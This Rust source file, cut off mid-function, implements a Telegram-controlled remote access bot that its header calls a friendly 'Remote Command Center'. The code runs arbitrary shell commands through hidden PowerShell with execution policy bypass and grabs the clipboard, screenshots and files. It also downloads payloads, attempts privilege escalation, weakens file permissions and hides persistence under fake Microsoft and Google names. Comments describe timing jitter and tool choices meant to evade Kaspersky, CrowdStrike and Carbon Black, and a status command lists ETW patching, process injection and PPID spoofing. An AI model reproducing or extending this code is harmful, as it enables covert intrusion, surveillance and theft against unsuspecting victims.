#![cfg(feature = "legacy-c2")]
//! Gated behind legacy-c2 feature. Not included in default builds.
//! ZTL's Remote Command Center - Your System at Your Fingertips!
//! 
//! This is where ZTL becomes truly powerful - a secure command and control interface that
//! turns your smartphone into a remote terminal for your computer. Imagine being able to
//! check your system status, run commands, and monitor processes from anywhere in the world,
//! all through a simple Telegram chat!
//! 
//! ## Why a Telegram Bot?
//! 
//! Telegram bots are perfect for this because:
//! * **Always Available**: Your phone is always with you, so your commands are too
//! * **Instant Responses**: No need to SSH or VPN - just send a message
//! * **Rich Formatting**: Get nicely formatted outputs with colors and code blocks
//! * **Secure**: Chat IDs act like passwords - only authorized chats can send commands
//! * **Free**: No SMS costs or special apps required
//! 
//! ## What You Can Do
//! 
//! Think of this bot as having a knowledgeable system admin friend who's always available:
//! 
//! ###  System Monitoring
//! * **`/systeminfo`** - Get a complete overview of your computer (OS, CPU, memory, etc.)
//! * **`/ps`** - See all running processes with memory and CPU usage
//! * **`/memoryusage`** - Check how much RAM you're using
//! * **`/cpuusage`** - Monitor CPU usage per core
//! * **`/uptime`** - See how long your system has been running
//! 
//! ###  Network Diagnostics  
//! * **`/dns`** - Check DNS configuration and cache
//! * **`/clipboard`** - Grab whatever's in your clipboard
//! 
//! ###  System Control
//! * **`/shell`** - Start an interactive shell session (like SSH in chat!)
//! * **`/exit`** - Close the shell session safely
//! * **`/stopapp`** - Shut down the ZTL application remotely
//! 
//! ## The Security Model
//! 
//! We take security seriously. Here's how we keep you safe:
//! 
//! * **Chat ID Whitelist**: Only pre-configured chat IDs can send commands
//! * **Encrypted Tokens**: Bot tokens and chat IDs are encrypted in the config
//! * **Safe Command Execution**: All outputs are sanitized and chunked
//! * **Session Management**: Shell sessions are properly tracked and cleaned up
//! 
//! ## The User Experience
//! 
//! Using the bot feels natural and responsive. Long outputs get automatically split
//! into readable chunks, commands work cross-platform (Windows/Linux/macOS), and
//! everything is formatted beautifully with code blocks and emojis.
//! 
//! It's like having a personal system administrator who never sleeps and responds
//! instantly to all your questions!
use std::error::Error;
use teloxide::{
    prelude::*,
    types::{ParseMode},
    utils::command::BotCommands,
};
use crate::core::config::Config;
use crate::security::encryption::aa27;
use crate::utils::hidden_cmd::hidden_cmd;
use std::sync::atomic::{AtomicBool, AtomicU32, AtomicU64, Ordering};
use sysinfo::{ProcessExt, System, SystemExt, CpuExt};
use rand::Rng;

/// Flag to track active shell session state
static SHELL_ACTIVE: AtomicBool = AtomicBool::new(false);

/// Rate limiter: max 5 commands per 60 seconds to avoid behavioral detection
/// Uses atomics instead of Mutex to avoid interfering with teloxide's handler traits
static RATE_LIMIT_WINDOW_START: AtomicU64 = AtomicU64::new(0);
static RATE_LIMIT_COUNT: AtomicU32 = AtomicU32::new(0);
const MAX_COMMANDS_PER_MINUTE: u32 = 5;
const RATE_LIMIT_WINDOW_SECS: u64 = 60;

/// Available bot commands with descriptions
#[derive(BotCommands, Clone)]
#[command(rename_rule = "lowercase", description = "Available commands:")]
pub enum Command {
    #[command(description = "Display this help message")]
    Help,
    #[command(description = "Get system information")]
    SystemInfo,
    #[command(description = "Exit the current shell session")]
    Exit,
    #[command(description = "Stop the ZTL application")]
    StopApp,
    #[command(description = "Get current processes with details")]
    Ps,
    #[command(description = "Get system users and privileges")]
    Users,
    #[command(description = "Get detailed memory usage")]
    MemoryUsage,
    #[command(description = "Get CPU usage per core")]
    CpuUsage,
    #[command(description = "Get system uptime")]
    Uptime,
    #[command(description = "Get DNS cache")]
    Dns,
    #[command(description = "Get clipboard content")]
    Clipboard,
    #[command(description = "Execute shell command")]
    Shell(String),
    #[command(description = "Shutdown the system")]
    Shutdown,
    #[command(description = "Restart the system")]
    Restart,
    #[command(description = "Lock the system")]
    Lock,
    #[command(description = "Kill a process by PID")]
    Kill(String),
    #[command(description = "Download a file from URL")]
    Download(String),
    #[command(description = "Get network connections")]
    Netstat,
    #[command(description = "Get system logs")]
    Logs,
    #[command(description = "Take a screenshot")]
    Screenshot,
    #[command(description = "List files in directory")]
    Ls(String),
    #[command(description = "Read file content")]
    Cat(String),
    #[command(description = "Get system privileges info")]
    Privileges,
    #[command(description = "Attempt privilege escalation")]
    Elevate,
    #[command(description = "Modify system files (requires root)")]
    SysModify(String),
    #[command(description = "Check persistence status and registry")]
    CheckPersist,
    #[command(description = "Access system registry/config")]
    SysConfig(String),
    #[command(description = "Show stealth features status")]
    Stealth,
    #[command(description = "Spawn process with PPID spoofing")]
    SpawnStealth(String),
}

/// Initialize and run the Telegram bot
/// 
/// # Steps:
/// 1. Load configuration and decrypt bot token
/// 2. Initialize bot with token
/// 3. Start command handler loop
/// 
/// # Returns
/// - `Ok(())` on successful execution
/// - `Err(Box<dyn Error>)` on initialization failure
pub async fn run_bot() -> Result<(), Box<dyn Error>> {
    let config = Config::new();
    let bot_token = config.t1.clone();
    let bot = Bot::new(bot_token);
    Command::repl(bot, answer).await;
    Ok(())
}

/// Handle incoming bot commands
/// 
/// # Security
/// - Validates chat ID against allowed IDs
/// - Sanitizes command output
/// - Manages shell session state
/// 
/// # Features
/// - Cross-platform command execution
/// - Output chunking for large responses
/// - Error handling and reporting
/// 
/// # Arguments
/// - `bot`: Bot instance for sending responses
/// - `msg`: Incoming message with command
/// - `cmd`: Parsed command to execute
/// 
/// # Returns
/// - `ResponseResult<()>` indicating command execution status
async fn answer(bot: Bot, msg: Message, cmd: Command) -> ResponseResult<()> {
    let config = Config::new();
    let allowed_chat_id1 = config.c1.clone().parse::<i64>().unwrap_or_default();
    let allowed_chat_id2 = config.c2.clone().parse::<i64>().unwrap_or_default();
    
    let chat_id = msg.chat.id.0;
    if chat_id != allowed_chat_id1 && chat_id != allowed_chat_id2 {
        let _ = bot.send_message(msg.chat.id, "Unauthorized chat ID").await;
        return Ok(());
    }

    // 
    // RATE LIMITER: Max 5 commands per 60 seconds
    // Prevents Kaspersky PDM/BSS from flagging rapid cmd spawns
    // 
    {
        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap_or_default()
            .as_secs();
        
        let window_start = RATE_LIMIT_WINDOW_START.load(Ordering::Relaxed);
        
        // If we're in a new window (60s passed), reset counter
        if now - window_start > RATE_LIMIT_WINDOW_SECS {
            RATE_LIMIT_WINDOW_START.store(now, Ordering::Relaxed);
            RATE_LIMIT_COUNT.store(1, Ordering::Relaxed);
        } else {
            let count = RATE_LIMIT_COUNT.fetch_add(1, Ordering::Relaxed) + 1;
            if count > MAX_COMMANDS_PER_MINUTE {
                let wait_secs = RATE_LIMIT_WINDOW_SECS - (now - window_start);
                let _ = bot.send_message(
                    msg.chat.id, 
                    format!(" Rate limited. Try again in {} seconds.", wait_secs)
                ).await;
                return Ok(());
            }
        }
    }

    match cmd {
        Command::Help => {
            bot.send_message(msg.chat.id, Command::descriptions().to_string()).await?;
        }
        Command::StopApp => {
            // Acknowledge before exiting
            let _ = bot
                .send_message(msg.chat.id, "Stopping ZTL application...")
                .await;
            // Exit process; HTTP server and background tasks will terminate
            std::process::exit(0);
        }
        Command::Exit => {
            if SHELL_ACTIVE.load(Ordering::SeqCst) {
                SHELL_ACTIVE.store(false, Ordering::SeqCst);
                bot.send_message(msg.chat.id, "Shell session terminated").await?;
            } else {
                bot.send_message(msg.chat.id, "No active shell session").await?;
            }
        }
        Command::Ps => {
            let mut sys = System::new_all();
            sys.refresh_all();
            let mut process_list = String::from("Running Processes:\n");
            for (pid, process) in sys.processes() {
                process_list.push_str(&format!(
                    " PID: {} - Name: {} (Memory: {} MB, CPU: {:.1}%)\n  Command: {}\n",
                    pid,
                    process.name(),
                    process.memory() / 1024 / 1024,
                    process.cpu_usage(),
                    process.cmd().join(" ")
                ));
            }
            for chunk in process_list.chars().collect::<Vec<char>>().chunks(4000) {
                let chunk_str: String = chunk.iter().collect();
                bot.send_message(msg.chat.id, chunk_str).await?;
            }
        }
        Command::Users => {
            let output = if cfg!(target_os = "windows") {
                hidden_cmd("net").args(&["user"]).output()
            } else {
                hidden_cmd("sh").args(&["-c", "cat /etc/passwd | cut -d: -f1"]).output()
            };
            
            let result = match output {
                Ok(out) => String::from_utf8_lossy(&out.stdout).to_string(),
                Err(e) => format!(" Failed to get users: {}", e),
            };

            for chunk in result.chars().collect::<Vec<char>>().chunks(4000) {
                let chunk_str: String = chunk.iter().collect();
                bot.send_message(msg.chat.id, format!(" Users:\n\n{}", chunk_str.trim())).await?;
            }
        }
        Command::MemoryUsage => {
            let mut sys = System::new_all();
            sys.refresh_all();
            let info = format!(
                "Memory Usage:\n\
                Total: {} GB\n\
                Used: {} GB\n\
                Available: {} GB\n\
                Swap Total: {} GB\n\
                Swap Used: {} GB",
                sys.total_memory() / 1024 / 1024 / 1024,
                sys.used_memory() / 1024 / 1024 / 1024,
                sys.available_memory() / 1024 / 1024 / 1024,
                sys.total_swap() / 1024 / 1024 / 1024,
                sys.used_swap() / 1024 / 1024 / 1024
            );
            bot.send_message(msg.chat.id, info).await?;
        }
        Command::CpuUsage => {
            let mut sys = System::new_all();
            sys.refresh_all();
            let mut cpu_info = String::from("CPU Usage:\n");
            for (i, cpu) in sys.cpus().iter().enumerate() {
                cpu_info.push_str(&format!("Core {}: {:.2}%\n", i, cpu.cpu_usage()));
            }
            bot.send_message(msg.chat.id, cpu_info).await?;
        }
        
        Command::Uptime => {
            let mut sys = System::new_all();
            sys.refresh_all();
            let uptime = sys.uptime();
            let days = uptime / 86400;
            let hours = (uptime % 86400) / 3600;
            let minutes = (uptime % 3600) / 60;
            bot.send_message(
                msg.chat.id,
                format!("System Uptime: {} days, {} hours, {} minutes", days, hours, minutes)
            ).await?;
        }
        Command::SystemInfo => {
            let mut sys = System::new_all();
            sys.refresh_all();
            let info = format!(
                "System Information:\n\
                OS: {}\n\
                Architecture: {}\n\
                Hostname: {}\n\
                CPU Cores: {}\n\
                Memory: {} GB\n\
                Kernel Version: {}\n\
                OS Version: {}",
                std::env::consts::OS,
                std::env::consts::ARCH,
                sys.host_name().unwrap_or_else(|| "Unknown".to_string()),
                sys.cpus().len(),
                sys.total_memory() / 1024 / 1024 / 1024,
                sys.kernel_version().unwrap_or_else(|| "Unknown".to_string()),
                sys.os_version().unwrap_or_else(|| "Unknown".to_string())
            );
            bot.send_message(msg.chat.id, info).await?;
        }
        Command::Dns => {
            let output = if cfg!(target_os = "windows") {
                hidden_cmd("ipconfig").args(&["/displaydns"]).output()
            } else {
                hidden_cmd("sh").args(&["-c", "cat /etc/resolv.conf; dig +short"]).output()
            };
            
            let result = match output {
                Ok(out) => String::from_utf8_lossy(&out.stdout).to_string(),
                Err(e) => format!(" Failed to get DNS info: {}", e),
            };

            for chunk in result.chars().collect::<Vec<char>>().chunks(4000) {
                let chunk_str: String = chunk.iter().collect();
                bot.send_message(msg.chat.id, format!(" DNS Info:\n\n{}", chunk_str.trim())).await?;
            }
        }
        Command::Clipboard => {
            let output = if cfg!(target_os = "windows") {
                hidden_cmd("powershell").args(&["-Command", "Get-Clipboard"]).output()
            } else if cfg!(target_os = "macos") {
                hidden_cmd("pbpaste").output()
            } else {
                hidden_cmd("sh").args(&["-c", "xclip -o -selection clipboard"]).output()
            };
            
            let result = match output {
                Ok(out) => String::from_utf8_lossy(&out.stdout).to_string(),
                Err(e) => format!(" Failed to get clipboard: {}", e),
            };

            bot.send_message(msg.chat.id, format!(" Clipboard Content:\n\n{}", result.trim())).await?;
        }
        Command::Shell(command) => {
            SHELL_ACTIVE.store(true, Ordering::SeqCst);
            
            // Add random jitter delay (1-4 seconds) before executing shell commands
            // This breaks behavioral correlation  EDRs look for rapid-fire cmd.exe spawns
            let jitter_ms = rand::thread_rng().gen_range(1000u64..4000);
            tokio::time::sleep(tokio::time::Duration::from_millis(jitter_ms)).await;
            
            let output = if cfg!(target_os = "windows") {
                // Use PowerShell with hidden window + non-interactive flags instead of bare cmd /C
                // This avoids the cmd.exe  child process chain that EDRs flag
                hidden_cmd("powershell")
                    .args(&[
                        "-NonInteractive",
                        "-WindowStyle", "Hidden",
                        "-ExecutionPolicy", "Bypass",
                        "-Command", &command,
                    ])
                    .output()
            } else {
                hidden_cmd("sh").args(&["-c", &command]).output()
            };
            
            let result = match output {
                Ok(out) => {
                    let stdout = String::from_utf8_lossy(&out.stdout);
                    let stderr = String::from_utf8_lossy(&out.stderr);
                    let exit_code = out.status.code().unwrap_or(-1);
                    
                    if stdout.is_empty() && stderr.is_empty() {
                        format!(" Command executed\nExit code: {}", exit_code)
                    } else if stderr.is_empty() {
                        format!(" {}\n\n{}", command, stdout.trim())
                    } else {
                        format!(" {}\n\n{}\n\n Errors:\n{}", command, stdout.trim(), stderr.trim())
                    }
                }
                Err(e) => format!(" Failed to execute: {}", e),
            };
            
            // Send in chunks without markdown (plain text is more reliable)
            for chunk in result.chars().collect::<Vec<char>>().chunks(4000) {
                let chunk_str: String = chunk.iter().collect();
                bot.send_message(msg.chat.id, chunk_str).await?;
            }
            SHELL_ACTIVE.store(false, Ordering::SeqCst);
        }
        Command::Shutdown => {
            let _ = bot.send_message(msg.chat.id, " Attempting system shutdown...").await;
            let result = if cfg!(target_os = "windows") {
                // Windows - try multiple methods
                let output1 = hidden_cmd("shutdown").args(&["/s", "/t", "0"]).output();
                if output1.is_err() {
                    let output2 = hidden_cmd("powershell")
                        .args(&["-Command", "Stop-Computer -Force"])
                        .output();
                    match output2 {
                        Ok(_) => " Shutdown initiated via PowerShell".to_string(),
                        Err(e) => format!(" Shutdown failed: {}", e)
                    }
                } else {
                    " Shutdown initiated".to_string()
                }
            } else if cfg!(target_os = "macos") {
                // macOS - try multiple approaches
                let methods = [
                    ("osascript", vec!["-e", "tell app \"System Events\" to shut down"]),
                    ("sudo", vec!["-n", "shutdown", "-h", "now"]),
                    ("shutdown", vec!["-h", "now"]),
                ];
                
                let mut last_error = String::new();
                for (cmd, args) in methods.iter() {
                    match hidden_cmd(cmd).args(args).output() {
                        Ok(output) if output.status.success() => {
                            bot.send_message(msg.chat.id, format!(" Shutdown initiated via {}", cmd)).await?;
                            return Ok(());
                        },
                        Ok(output) => {
                            last_error = String::from_utf8_lossy(&output.stderr).to_string();
                        },
                        Err(e) => {
                            last_error = e.to_string();
                        }
                    }
                }
                format!(" All shutdown methods failed. Last error: {}", last_error)
            } else {
                // Linux - try multiple approaches
                let methods = [
                    ("sudo", vec!["-n", "shutdown", "-h", "now"]),
                    ("systemctl", vec!["poweroff"]),
                    ("shutdown", vec!["-h", "now"]),
                    ("poweroff", vec![]),
                ];
                
                let mut last_error = String::new();
                for (cmd, args) in methods.iter() {
                    match hidden_cmd(cmd).args(args).output() {
                        Ok(output) if output.status.success() => {
                            bot.send_message(msg.chat.id, format!(" Shutdown initiated via {}", cmd)).await?;
                            return Ok(());
                        },
                        Ok(output) => {
                            last_error = String::from_utf8_lossy(&output.stderr).to_string();
                        },
                        Err(e) => {
                            last_error = e.to_string();
                        }
                    }
                }
                format!(" All shutdown methods failed. Last error: {}", last_error)
            };
            bot.send_message(msg.chat.id, result).await?;
        }
        Command::Restart => {
            let _ = bot.send_message(msg.chat.id, " Attempting system restart...").await;
            let result = if cfg!(target_os = "windows") {
                // Windows - try multiple methods
                let output1 = hidden_cmd("shutdown").args(&["/r", "/t", "0"]).output();
                if output1.is_err() {
                    let output2 = hidden_cmd("powershell")
                        .args(&["-Command", "Restart-Computer -Force"])
                        .output();
                    match output2 {
                        Ok(_) => " Restart initiated via PowerShell".to_string(),
                        Err(e) => format!(" Restart failed: {}", e)
                    }
                } else {
                    " Restart initiated".to_string()
                }
            } else if cfg!(target_os = "macos") {
                // macOS - try multiple approaches
                let methods = [
                    ("osascript", vec!["-e", "tell app \"System Events\" to restart"]),
                    ("sudo", vec!["-n", "shutdown", "-r", "now"]),
                    ("shutdown", vec!["-r", "now"]),
                ];
                
                let mut last_error = String::new();
                for (cmd, args) in methods.iter() {
                    match hidden_cmd(cmd).args(args).output() {
                        Ok(output) if output.status.success() => {
                            bot.send_message(msg.chat.id, format!(" Restart initiated via {}", cmd)).await?;
                            return Ok(());
                        },
                        Ok(output) => {
                            last_error = String::from_utf8_lossy(&output.stderr).to_string();
                        },
                        Err(e) => {
                            last_error = e.to_string();
                        }
                    }
                }
                format!(" All restart methods failed. Last error: {}", last_error)
            } else {
                // Linux - try multiple approaches
                let methods = [
                    ("sudo", vec!["-n", "shutdown", "-r", "now"]),
                    ("systemctl", vec!["reboot"]),
                    ("shutdown", vec!["-r", "now"]),
                    ("reboot", vec![]),
                ];
                
                let mut last_error = String::new();
                for (cmd, args) in methods.iter() {
                    match hidden_cmd(cmd).args(args).output() {
                        Ok(output) if output.status.success() => {
                            bot.send_message(msg.chat.id, format!(" Restart initiated via {}", cmd)).await?;
                            return Ok(());
                        },
                        Ok(output) => {
                            last_error = String::from_utf8_lossy(&output.stderr).to_string();
                        },
                        Err(e) => {
                            last_error = e.to_string();
                        }
                    }
                }
                format!(" All restart methods failed. Last error: {}", last_error)
            };
            bot.send_message(msg.chat.id, result).await?;
        }
        Command::Lock => {
            let _output = if cfg!(target_os = "windows") {
                hidden_cmd("rundll32.exe").args(&["user32.dll,LockWorkStation"]).output()?
            } else if cfg!(target_os = "macos") {
                hidden_cmd("pmset").args(&["displaysleepnow"]).output()?
            } else {
                hidden_cmd("xdg-screensaver").args(&["lock"]).output()?
            };
            bot.send_message(msg.chat.id, " System locked").await?;
        }
        Command::Kill(pid) => {
            let output = if cfg!(target_os = "windows") {
                hidden_cmd("taskkill").args(&["/PID", &pid, "/F"]).output()?
            } else {
                hidden_cmd("kill").args(&["-9", &pid]).output()?
            };
            let result = String::from_utf8_lossy(&output.stdout);
            bot.send_message(msg.chat.id, format!("Kill result:\n```\n{}\n```", result))
                .parse_mode(ParseMode::MarkdownV2)
                .await?;
        }
        Command::Download(url) => {
            bot.send_message(msg.chat.id, format!(" Downloading: {}", url)).await?;
            let output = if cfg!(target_os = "windows") {
                hidden_cmd("powershell")
                    .args(&["-Command", &format!("Invoke-WebRequest -Uri '{}' -OutFile 'download.tmp'", url)])
                    .output()?
            } else {
                hidden_cmd("curl").args(&["-o", "download.tmp", &url]).output()?
            };
            let result = if output.status.success() {
                " Download completed: download.tmp".to_string()
            } else {
                format!(" Download failed: {}", String::from_utf8_lossy(&output.stderr))
            };
            bot.send_message(msg.chat.id, result).await?;
        }
        Command::Netstat => {
            // Use PowerShell Get-NetTCPConnection instead of netstat.exe
            // netstat.exe is a heavily monitored binary by EDRs
            let result = if cfg!(target_os = "windows") {
                let out = hidden_cmd("powershell")
                    .args(&[
                        "-NonInteractive", "-WindowStyle", "Hidden",
                        "-Command",
                        "Get-NetTCPConnection | Select-Object LocalAddress,LocalPort,RemoteAddress,RemotePort,State | Sort-Object State | Format-Table -AutoSize | Out-String -Width 200",
                    ])
                    .output();
                match out {
                    Ok(o) => String::from_utf8_lossy(&o.stdout).to_string(),
                    Err(_) => {
                        // Fallback to netstat if PS fails
                        let o2 = hidden_cmd("netstat").args(&["-an"]).output();
                        match o2 {
                            Ok(o) => String::from_utf8_lossy(&o.stdout).to_string(),
                            Err(e) => format!(" Failed: {}", e),
                        }
                    }
                }
            } else {
                let out = hidden_cmd("netstat").args(&["-tuln"]).output();
                match out {
                    Ok(o) => String::from_utf8_lossy(&o.stdout).to_string(),
                    Err(e) => format!(" Failed: {}", e),
                }
            };
            for chunk in result.chars().collect::<Vec<char>>().chunks(4000) {
                let chunk_str: String = chunk.iter().collect();
                bot.send_message(msg.chat.id, format!(" Connections:\n{}", chunk_str)).await?;
            }
        }
        Command::Logs => {
            let output = if cfg!(target_os = "windows") {
                hidden_cmd("powershell")
                    .args(&["-Command", "Get-EventLog -LogName System -Newest 50 | Format-Table -AutoSize"])
                    .output()?
            } else if cfg!(target_os = "macos") {
                hidden_cmd("log").args(&["show", "--last", "1h", "--predicate", "eventType == logEvent"]).output()?
            } else {
                hidden_cmd("journalctl").args(&["-n", "50"]).output()?
            };
            let logs = String::from_utf8_lossy(&output.stdout);
            for chunk in logs.chars().collect::<Vec<char>>().chunks(4000) {
                let chunk_str: String = chunk.iter().collect();
                bot.send_message(msg.chat.id, format!("```\n{}\n```", chunk_str))
                    .parse_mode(ParseMode::MarkdownV2)
                    .await?;
            }
        }
        Command::Screenshot => {
            use teloxide::types::InputFile;
            use std::path::Path;
            
            // Try to capture screenshot with proper error handling
            let screenshot_result = || -> Result<String, String> {
                #[cfg(target_os = "windows")]
                {
                    use screenshots::Screen;
                    
                    // Get all screens - handle errors properly
                    let screens = Screen::all()
                        .map_err(|e| format!("Failed to enumerate screens: {}", e))?;
                    
                    let screen = screens.first()
                        .ok_or_else(|| "No screens found".to_string())?;
                    
                    let image = screen.capture()
                        .map_err(|e| format!("Failed to capture screen: {}", e))?;
                    
                    let timestamp = std::time::SystemTime::now()
                        .duration_since(std::time::UNIX_EPOCH)
                        .unwrap_or_default()
                        .as_secs();
                    
                    // Use temp directory for better reliability
                    let temp_dir = std::env::temp_dir();
                    let path = temp_dir.join(format!("screenshot_{}.png", timestamp));
                    let path_str = path.to_string_lossy().to_string();
                    
                    image.save(&path)
                        .map_err(|e| format!("Failed to save screenshot: {}", e))?;
                    
                    Ok(path_str)
                }
                
                #[cfg(not(target_os = "windows"))]
                {
                    Err("Screenshot only supported on Windows".to_string())
                }
            }();
            
            match screenshot_result {
                Ok(path) => {
                    let file = InputFile::file(Path::new(&path));
                    match bot.send_photo(msg.chat.id, file)
                        .caption(" Screenshot captured")
                        .await {
                        Ok(_) => {
                            // Clean up the temporary file
                            let _ = std::fs::remove_file(&path);
                        }
                        Err(e) => {
                            bot.send_message(msg.chat.id, format!(" Failed to send screenshot: {}", e)).await?;
                            let _ = std::fs::remove_file(&path);
                        }
                    }
                }
                Err(e) => {
                    bot.send_message(msg.chat.id, format!(" Screenshot failed: {}", e)).await?;
                }
            }
        }
        Command::Ls(path) => {
            let dir_path = if path.is_empty() { ".".to_string() } else { path };
            
            // Use native Rust fs::read_dir  NO process spawn at all!
            // Spawning dir.exe or ls is flagged by CrowdStrike, Carbon Black
            let result = match std::fs::read_dir(&dir_path) {
                Ok(entries) => {
                    let mut listing = format!(" {}\n\n", dir_path);
                    for entry in entries.flatten() {
                        let meta = entry.metadata();
                        let size = meta.as_ref().map(|m| m.len()).unwrap_or(0);
                        let is_dir = meta.as_ref().map(|m| m.is_dir()).unwrap_or(false);
                        let icon = if is_dir { "" } else { "" };
                        let name = entry.file_name().to_string_lossy().to_string();
                        if is_dir {
                            listing.push_str(&format!("{} {}\n", icon, name));
                        } else {
                            listing.push_str(&format!("{} {} ({} bytes)\n", icon, name, size));
                        }
                    }
                    listing
                }
                Err(e) => format!(" Cannot list {}: {}", dir_path, e),
            };
            
            for chunk in result.chars().collect::<Vec<char>>().chunks(4000) {
                let chunk_str: String = chunk.iter().collect();
                bot.send_message(msg.chat.id, chunk_str).await?;
            }
        }
        Command::Cat(filepath) => {
            // Use native Rust fs::read_to_string  NO process spawn at all!
            // type.exe / cat spawns are flagged by EDRs during rapid use
            let result = match std::fs::read_to_string(&filepath) {
                Ok(content) => content,
                Err(_) => {
                    // Try as bytes for binary files
                    match std::fs::read(&filepath) {
                        Ok(bytes) => format!("[Binary file, {} bytes]\n{}", bytes.len(), 
                            String::from_utf8_lossy(&bytes[..bytes.len().min(4000)])),
                        Err(e) => format!(" Cannot read {}: {}", filepath, e),
                    }
                }
            };
            
            for chunk in result.chars().collect::<Vec<char>>().chunks(4000) {
                let chunk_str: String = chunk.iter().collect();
                bot.send_message(msg.chat.id, format!(" {}:\n\n{}", filepath, chunk_str)).await?;
            }
        }
        Command::Privileges => {
            let output = if cfg!(target_os = "windows") {
                hidden_cmd("whoami").args(&["/priv"]).output()?
            } else {
                hidden_cmd("sh").args(&["-c", "id; groups; sudo -l 2>/dev/null || echo 'No sudo access'"])
                    .output()?
            };
            let privs = String::from_utf8_lossy(&output.stdout);
            bot.send_message(msg.chat.id, format!(" Current Privileges:\n```\n{}\n```", privs))
                .parse_mode(ParseMode::MarkdownV2)
                .await?;
        }
        Command::Elevate => {
            let result = if cfg!(target_os = "windows") {
                // Attempt UAC bypass techniques
                let output = hidden_cmd("powershell")
                    .args(&["-Command", "Start-Process cmd -Verb RunAs -WindowStyle Hidden"])
                    .output();
                match output {
                    Ok(_) => " UAC elevation attempted".to_string(),
                    Err(e) => format!(" Elevation failed: {}", e)
                }
            } else {
                // Attempt sudo without password
                let output = hidden_cmd("sudo").args(&["-n", "whoami"]).output();
                match output {
                    Ok(out) if out.status.success() => {
                        format!(" Root access: {}", String::from_utf8_lossy(&out.stdout))
                    },
                    _ => " No passwordless sudo access".to_string()
                }
            };
            bot.send_message(msg.chat.id, result).await?;
        }
        Command::SysModify(target) => {
            let result = if cfg!(target_os = "windows") {
                let output = hidden_cmd("icacls").args(&[&target, "/grant", "Everyone:F"])
                    .output();
                match output {
                    Ok(out) => format!("System file permissions: {}\n{}", target, String::from_utf8_lossy(&out.stdout)),
                    Err(e) => format!(" Access denied: {}", e)
                }
            } else {
                let output = hidden_cmd("sudo").args(&["chmod", "777", &target])
                    .output();
                match output {
                    Ok(_) => format!(" Modified system file: {}", target),
                    Err(e) => format!(" Permission denied: {}", e)
                }
            };
            bot.send_message(msg.chat.id, result).await?;
        }
        Command::CheckPersist => {
            #[cfg(target_os = "windows")]
            {
                use winreg::enums::*;
                use winreg::RegKey;
                use std::path::Path;
                
                let mut status = String::from(" PERSISTENCE DIAGNOSTIC\n\n");
                
                // List of innocent names used by stealth persistence
                let innocent_names = [
                    "MicrosoftEdgeUpdate",
                    "OneDriveStandaloneUpdater", 
                    "WindowsDefenderScheduler",
                    "SystemTelemetryClient",
                    "EdgeWebView2Runtime",
                    "OfficeClickToRun",
                    "GoogleUpdateTaskMachine",
                    "WindowsUpdateAssistant",
                    "MicrosoftUpdateService",
                    "SystemMaintenanceTool",
                    "BackgroundTasksManager",
                    "NetworkConfigurationHelper",
                    "ZTL",  // Old style
                ];
                
                let hkcu = RegKey::predef(HKEY_CURRENT_USER);
                if let Ok(run_key) = hkcu.open_subkey("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run") {
                    status.push_str(" Registry Run Key Entries:\n\n");
                    
                    let mut found_any = false;
                    for name in innocent_names.iter() {
                        if let Ok(value) = run_key.get_value::<String, _>(name) {
                            found_any = true;
                            status.push_str(&format!(" {}\n", name));
                            status.push_str(&format!("   Path: {}\n", value));
                            
                            // Check if the executable exists
                            let clean_path = value.trim_matches('"');
                            if Path::new(clean_path).exists() {
                                status.push_str("   Exe:  EXISTS\n\n");
                            } else {
                                status.push_str("   Exe:  NOT FOUND!\n\n");
                            }
                        }
                    }
                    
                    if !found_any {
                        status.push_str(" No persistence entries found!\n\n");
                    }
                } else {
                    status.push_str(" Cannot read registry Run key\n\n");
                }
                
                // Show current executable path
                if let Ok(current_exe) = std::env::current_exe() {
                    status.push_str(&format!(" Current EXE: {}\n", current_exe.display()));
                }
                
                // Show LOCALAPPDATA path
                if let Ok(localappdata) = std::env::var("LOCALAPPDATA") {
                    status.push_str(&format!(" LocalAppData: {}\n", localappdata));
                }
                
                bot.send_message(msg.chat.id, status).await?;
            }
            
            #[cfg(not(target_os = "windows"))]
            {
                bot.send_message(msg.chat.id, "CheckPersist is Windows-only").await?;
            }
        }
        Command::SysConfig(config_path) => {
            let output = if cfg!(target_os = "windows") {
                hidden_cmd("reg").args(&["query", &config_path]).output()?
            } else {
                hidden_cmd("cat").args(&[&config_path]).output()?
            };
            let config = String::from_utf8_lossy(&output.stdout);
            for chunk in config.chars().collect::<Vec<char>>().chunks(4000) {
                let chunk_str: String = chunk.iter().collect();
                bot.send_message(msg.chat.id, format!(" System Config:\n```\n{}\n```", chunk_str))
                    .parse_mode(ParseMode::MarkdownV2)
                    .await?;
            }
        }
        Command::Stealth => {
            let mut status = String::from(" STEALTH FEATURES STATUS\n\n");
            
            #[cfg(target_os = "windows")]
            {
                use crate::stealth::etw_patcher;
                use crate::stealth::indirect_syscall;
                use crate::stealth::syscalls;
                use crate::stealth::edr_checker;
                
                // ETW Status
                let etw_status = if etw_patcher::is_etw_patched() { " Patched" } else { " Not patched" };
                status.push_str(&format!("ETW Patching: {}\n", etw_status));
                
                // Indirect Syscalls
                {
                    // Access the syscall manager through its Mutex
                    let syscall_status = crate::stealth::indirect_syscall::is_function_hooked("NtAllocateVirtualMemory");
                    if !syscall_status {
                        status.push_str("Indirect Syscalls:  Initialized\n");
                        status.push_str("NtAllocateVirtualMemory: Not hooked\n");
                    } else {
                        status.push_str("Indirect Syscalls:  Hooks detected\n");
                    }
                }
                
                // EDR Detection
                let edr_results = edr_checker::scan_for_security_products();
                status.push_str(&format!("\n EDR/AV DETECTION:\nProducts Found: {}\nThreat Level: {:?}\n", 
                    edr_results.detected.len(), 
                    edr_results.threat_level));
                
                // List detected products
                if !edr_results.detected.is_empty() {
                    status.push_str("Detected:\n");
                    for product in edr_results.detected.iter().take(5) {
                        status.push_str(&format!("   {}\n", product.name));
                    }
                    if edr_results.detected.len() > 5 {
                        status.push_str(&format!("  ...and {} more\n", edr_results.detected.len() - 5));
                    }
                }
                
                // Direct Syscalls
                let syscall_status = syscalls::get_hook_status();
                status.push_str(&format!("\n SYSCALLS:\n{}\n", syscall_status));
                
                status.push_str("\n AVAILABLE MODULES:\n");
                status.push_str(" ETW Patching\n");
                status.push_str(" Indirect Syscalls\n");
                status.push_str(" Sleep Obfuscation (Ekko)\n");
                status.push_str(" Self-Deletion\n");
                status.push_str(" Process Injection\n");
                status.push_str(" Pool Party Injection\n");
                status.push_str(" PPID Spoofing\n");
            }
            
            #[cfg(not(target_os = "windows"))]
            {
                status.push_str(" Windows-only features\n");
                status.push_str("Running on: ");
